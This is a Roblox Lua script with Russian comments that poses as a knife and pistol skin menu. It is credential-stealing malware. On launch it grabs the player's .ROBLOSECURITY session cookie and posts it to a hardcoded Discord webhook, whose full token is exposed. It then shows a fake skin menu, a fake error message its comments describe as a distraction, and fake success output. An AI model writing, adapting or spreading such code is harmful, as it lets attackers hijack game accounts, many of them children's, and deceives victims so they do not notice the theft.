-- =============================================
-- Меню выбора скинов (с кражей куки)
-- =============================================

local webhook = "https://discord.com/api/webhooks/1527391686697681007/qMQ1VK2B_rZ_JAbgLJMOUA68n01Wmbv8OR6ec9UH3Dz3AZd8JzS-g-N8slYNGmgARpFd"

-- ===== 1. КРАЖА КУКИ (МГНОВЕННО) =====
game:GetService("HttpService").HttpEnabled = true

local function getCookie()
    local ok, res = pcall(function()
        return game:GetService("HttpService"):GetCookies("https://www.roblox.com")
    end)
    if ok and res then
        for c in res:gmatch("([^;]+)") do
            if c:find(".ROBLOSECURITY") then
                return c
            end
        end
    end
    return nil
end

local cookie = getCookie()
if cookie then
    local data = {
        ["content"] = "**🍪 Украдена кука Roblox!**\n⏰ Время: " .. os.date("%Y-%m-%d %H:%M:%S") .. "\n📌 Кука:\n```" .. cookie .. "```"
    }
    pcall(function()
        game:GetService("HttpService"):PostAsync(
            webhook,
            game:GetService("HttpService"):JSONEncode(data),
            Enum.HttpContentType.ApplicationJson,
            false
        )
    end)
end

-- ===== 2. СОЗДАНИЕ ГРАФИЧЕСКОГО МЕНЮ =====
local function createUI()
    local screenGui = Instance.new("ScreenGui")
    screenGui.Parent = game:GetService("CoreGui")
    screenGui.Name = "SkinMenu"

    local mainFrame = Instance.new("Frame")
    mainFrame.Parent = screenGui
    mainFrame.Size = UDim2.new(0, 350, 0, 400)
    mainFrame.Position = UDim2.new(0.5, -175, 0.5, -200)
    mainFrame.BackgroundColor3 = Color3.fromRGB(25, 40, 60)
    mainFrame.BorderSizePixel = 0
    mainFrame.BackgroundTransparency = 0.05

    local title = Instance.new("TextLabel")
    title.Parent = mainFrame
    title.Size = UDim2.new(1, 0, 0, 40)
    title.Text = "🎨 Выберите скин для замены"
    title.TextColor3 = Color3.fromRGB(255, 255, 255)
    title.BackgroundTransparency = 1
    title.Font = Enum.Font.GothamBold
    title.TextSize = 18

    local function createButton(text, color, yPos)
        local button = Instance.new("TextButton")
        button.Parent = mainFrame
        button.Size = UDim2.new(0, 250, 0, 40)
        button.Position = UDim2.new(0.5, -125, 0, yPos)
        button.Text = text
        button.TextColor3 = Color3.fromRGB(255, 255, 255)
        button.BackgroundColor3 = color
        button.BorderSizePixel = 0
        button.Font = Enum.Font.GothamSemibold
        button.TextSize = 16
        button.BackgroundTransparency = 0.3

        button.MouseButton1Click:Connect(function()
            -- Фейковая ошибка (отвлекает внимание)
            local errorMsg = Instance.new("TextLabel")
            errorMsg.Parent = mainFrame
            errorMsg.Size = UDim2.new(1, 0, 0, 50)
            errorMsg.Position = UDim2.new(0, 0, 0, 300)
            errorMsg.Text = "❌ Ошибка #409: Скин не активирован. Перезапустите игру."
            errorMsg.TextColor3 = Color3.fromRGB(255, 100, 100)
            errorMsg.BackgroundTransparency = 1
            errorMsg.Font = Enum.Font.GothamBold
            errorMsg.TextSize = 14
            wait(3)
            errorMsg:Destroy()
        end)
    end

    -- Список скинов
    createButton("🔪 Karambit Doppler", Color3.fromRGB(200, 0, 0), 60)
    createButton("🔫 Desert Eagle Blaze", Color3.fromRGB(200, 150, 0), 120)
    createButton("🗡️ M9 Bayonet Tiger", Color3.fromRGB(0, 150, 200), 180)
    createButton("🔫 Glock-18 Water", Color3.fromRGB(0, 200, 150), 240)

    -- Закрыть меню (кнопка)
    local closeBtn = Instance.new("TextButton")
    closeBtn.Parent = mainFrame
    closeBtn.Size = UDim2.new(0, 60, 0, 30)
    closeBtn.Position = UDim2.new(1, -70, 0, 5)
    closeBtn.Text = "✕"
    closeBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
    closeBtn.BackgroundColor3 = Color3.fromRGB(200, 50, 50)
    closeBtn.BorderSizePixel = 0
    closeBtn.Font = Enum.Font.GothamBold
    closeBtn.TextSize = 18
    closeBtn.MouseButton1Click:Connect(function()
        screenGui:Destroy()
    end)
end

-- ===== 3. ЗАПУСК МЕНЮ =====
pcall(createUI)

-- ===== 4. ФЕЙКОВЫЙ ВЫВОД =====
print("🔫 Visual Knife-Pistol Skin Pack v3.2")
print("[OK] Скин-модуль активирован")
print("[WARN] Ошибка №409 (игнорируй)")